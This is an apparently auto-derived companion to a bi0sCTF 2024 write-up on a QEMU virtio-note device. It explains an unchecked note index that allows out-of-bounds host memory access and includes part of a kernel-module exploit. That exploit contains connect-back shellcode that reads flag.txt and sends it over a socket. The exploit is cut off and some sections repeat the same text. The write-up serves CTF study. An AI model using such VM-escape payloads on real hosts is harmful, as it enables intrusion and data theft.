# Virtio-note

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-79B3F8E1C69B05F2`
> Repository: nobodyisnobody/write-ups
> Original path: bi0sCTF.2024/pwn/virtio-note/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/bi0sCTF.2024/pwn/virtio-note/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Bi 0 SCTF.2024
**Difficulty:** 

## Description

The challenge author (k1R4), provide us a qemu binary with a compiled-in virtio driver and debug symbols, source code of the virtio-driver, some notes, and an archive of the linux kernel source code used in the VM (kernel 6.7.2). I will not go in details of what are virtio drivers in qemu, it's a kind of hardware emulation drivers that are light on ressources, and that are supposed to be faster than a full emulated devices. The driver is separated in a backend, that is a virtio driver in qemu source code running on the host, and a frontend that is a virtio driver running in the guest VM kernel that communicate with the backend. You can read more about virtio backend from qemu doc: https://www.qemu.org/docs/master/devel/virtio-backends.html the challenge author give the link of a github repo that he used for writing his driver: https://github.com/matthias-prangl/virtio-mini. Personnaly I

## Concept

Good question, well if you look at request handling function, you can notice one thing: Depending on requested operation, a note is read or written from the requested index req->idx, but there are not checks anywhere to verify that the requested index is greater than 16, which is the default number of notes. So we have a OOB access to the notes VirtIONotetable, that's nice..

## Objective

Reproduce the documented solution for Virtio-note and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - The Challenge
- 1 - The Challenge (command 2)
- 1 - The Challenge (command 3)
- 2 - Where is the vulnerability ?

## Tools

file

## Phases

### analysis: 1 - The Challenge

The challenge author (k1R4), provide us a qemu binary with a compiled-in virtio driver and debug symbols, source code of the virtio-driver, some notes, and an archive of the linux kernel source code used in the VM (kernel 6.7.2). I will not go in details of what are virtio drivers in qemu, it's a kind of hardware emulation drivers that are light on ressources, and that are supposed to be faster than a full emulated devices. The driver is separated in a backend, that is a virtio driver in qemu so

```c
#include "qemu/osdep.h"
#include "hw/hw.h"
#include "hw/virtio/virtio.h"
#include "hw/virtio/virtio-note.h"
#include "qemu/iov.h"
#include "qemu/error-report.h"
#include "standard-headers/linux/virtio_ids.h"
#include "sysemu/runstate.h"

static uint64_t virtio_note_get_features(VirtIODevice *vdev, uint64_t f, Error **errp)
{
    return f;
}

static void virtio_note_set_status(VirtIODevice *vdev, uint8_t status)
{
    if (!vdev->vm_running) {
        return;
    }
    vdev->status = status;
}

static void virtio_note_handle_req(VirtIODevice *vdev, VirtQueue *vq) {
    VirtIONote *vnote = VIRTIO_NOTE(vdev);
    VirtQueueElement *vqe = 0;
    req_t *req = 0;

    while(!virtio_queue_ready(vq)) {
        return;
    }

    if (!runstate_check(RUN_STATE_RUNNING)) {
        return;
    }

    vqe = virtqueue_pop(vq, sizeof(VirtQueueElement));
    if(!vqe) goto end;

    if(vqe->out_sg->iov_len != sizeof(req_t)) goto end;
    req = calloc(1, sizeof(req_t));
    if(!req) goto end;
    if(iov_to_buf(vqe->out_sg, vqe->out_num, 0, req, vqe->out_sg->iov_len) != sizeof(req_t)) goto end;

    if(!vnote->notes[req->idx])
    {
        virtio_error(vdev, "Corrupted note encountered");
        goto end;
    }

    switch(req->op)
    {
        case READ:
            cpu_physical_memory_write(req->addr, vnote->notes[req->idx], NOTE_SZ);
            break;

        case WRITE:
            cpu_physical_memory_read(req->addr, vnote->notes[req->idx], NOTE_SZ);
            break;

        default:
            goto end;
    }

    virtqueue_push(vq, vqe, vqe->out_sg->iov_len);
    virtio_notify(vdev, vq);

end:
    g_free(vqe);
    free(req);
    return;
}

static void virtio_note_device_realize(DeviceState *dev, Error **errp) {
    VirtIODevice *vdev = VIRTIO_DEVICE(dev);
    VirtIONote *vnote = VIRTIO_NOTE(dev);
    virtio_init(vdev, VIRTIO_ID_NOTE, 0);
    vnote->vnq = virtio_add_queue(vdev, 4, virtio_note_handle_req);
    for(int i = 0; i notes[i] = calloc(NOTE_SZ, 1);
        if(!vnote->notes[i])
        {
            virtio_error(vdev, "Unable to initialize notes");
            return;
        }
    }
}

static void virtio_note_device_unrealize(DeviceState *dev) {
    VirtIODevice *vdev = VIRTIO_DEVICE(dev);
    VirtIONote *vnote = VIRTIO_NOTE(dev);
    for(int i = 0; i notes[i]);
        vnote->notes[i] = NULL;
    }
    virtio_cleanup(vdev);
}

static void virtio_note_class_init(ObjectClass *klass, void *data) {
    DeviceClass *dc = DEVICE_CLASS(klass);
    VirtioDeviceClass *vdc = VIRTIO_DEVICE_CLASS(klass);

    set_bit(DEVICE_CATEGORY_MISC, dc->categories);
    vdc->realize = virtio_note_device_realize;
    vdc->unrealize = virtio_note_device_unrealize;
    vdc->get_features = virtio_note_get_features;
    vdc->set_status = virtio_note_set_status;
}

static const TypeInfo virtio_note_info = {
    .name = TYPE_VIRTIO_NOTE,
    .parent = TYPE_VIRTIO_DEVICE,
    .instance_size = sizeof(VirtIONote),
    .class_init = virtio_note_class_init,
};

static void virtio_register_types(void) {
    type_register_static(&virtio_note_info);
}

type_init(virtio_register_types);
```

### analysis: 1 - The Challenge (command 2)

The challenge author (k1R4), provide us a qemu binary with a compiled-in virtio driver and debug symbols, source code of the virtio-driver, some notes, and an archive of the linux kernel source code used in the VM (kernel 6.7.2). I will not go in details of what are virtio drivers in qemu, it's a kind of hardware emulation drivers that are light on ressources, and that are supposed to be faster than a full emulated devices. The driver is separated in a backend, that is a virtio driver in qemu so

```c
vnote->vnq = virtio_add_queue(vdev, 4, virtio_note_handle_req);
```

### analysis: 1 - The Challenge (command 3)

The challenge author (k1R4), provide us a qemu binary with a compiled-in virtio driver and debug symbols, source code of the virtio-driver, some notes, and an archive of the linux kernel source code used in the VM (kernel 6.7.2). I will not go in details of what are virtio drivers in qemu, it's a kind of hardware emulation drivers that are light on ressources, and that are supposed to be faster than a full emulated devices. The driver is separated in a backend, that is a virtio driver in qemu so

```c
typedef struct VirtIONote {
    VirtIODevice parent_obj;
    VirtQueue *vnq;
    char *notes[N_NOTES];		// N_NOTES is 16
} VirtIONote;
```

### analysis: 2 - Where is the vulnerability ?

Good question, well if you look at request handling function, you can notice one thing: Depending on requested operation, a note is read or written from the requested index req->idx, but there are not checks anywhere to verify that the requested index is greater than 16, which is the default number of notes. So we have a OOB access to the notes VirtIONotetable, that's nice..

```c
switch(req->op)
    {
        case READ:
            cpu_physical_memory_write(req->addr, vnote->notes[req->idx], NOTE_SZ);
            break;

        case WRITE:
            cpu_physical_memory_read(req->addr, vnote->notes[req->idx], NOTE_SZ);
            break;

        default:
            goto end;
    }
```

### exploitation: 5 - The Exploit

I did not have the time to clean much the exploit ,or to rewrite it more cleanly. sorry in advance 🤷 The exploit in a kernel module that needs to be compiled , and loaded in to the VM, with insmod. It will make qemu execute the shellcode.. you have to replace the shellcode by yours..(I leave that as an exercise for you...) to compile it, just unpack the source or the kernel given by the challenge author, configure it as explained in the challenge readme. the you can create a simple Makefile (let

Documented artifact:
obj-m += mod.o
KDIR := ./linux-6.7.2/

all:
	$(MAKE) -C $(KDIR) M=$(PWD) modules

clean:
	$(MAKE) -C $(KDIR) M=$(PWD) clean

**Expected:** #include 
#include 
#include 
#include 
#include 
#include 

MODULE_LICENSE("GPL");
MODULE_AUTHOR("nobodyisnobody");
MODULE_DESCRIPTION("VirtIO Note Driver");

#define VIRTIO_ID_NOTE 42

#define READ 0
#define WRITE 1

// connect back shellcode, open flag.txt and send it on socket
unsigned char shellc[] = {0x48, 0x83, 0xec, 0x78, 0x6a, 0x29, 0x58, 0x99, 0x6a, 0x2, 0x5f, 0x6a, 0x1, 0x5e, 0xf, 0x5, 0x89, 0xc5, 0x97, 0xb0, 0x2a, 0x48, 0xb9, 0xfe, 0xff, 0xcf, 0x35, 0xfa, 0x0, 0x93, 0x3f, 0x48, 0xf7, 0xd9, 0x51, 0x54, 0x5e, 0xb2, 0x10, 0xf, 0x5, 0x48, 0x8d, 0x3d, 0x18, 0x0, 0x0, 0x0, 0x31, 0xf6, 0x6a, 0x2, 0x58, 0xf, 0x5, 0x89, 0xef, 0x89, 0xc6, 0x31, 0xd2, 0x6a, 0x78, 0x41, 0x5a, 0x6a, 0x28, 0x58, 0xf, 0x5, 0xeb, 0xfe, 0x66, 0x6c, 0x61, 0x67, 0x2e, 0x74, 0x78, 0x74, 0x0};

typedef struct req_t {
    unsigned int idx;
    phys_addr_t addr;
    int op;
} req_t;

struct virtio_

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `bi0sCTF.2024/pwn/virtio-note/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/bi0sCTF.2024/pwn/virtio-note/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
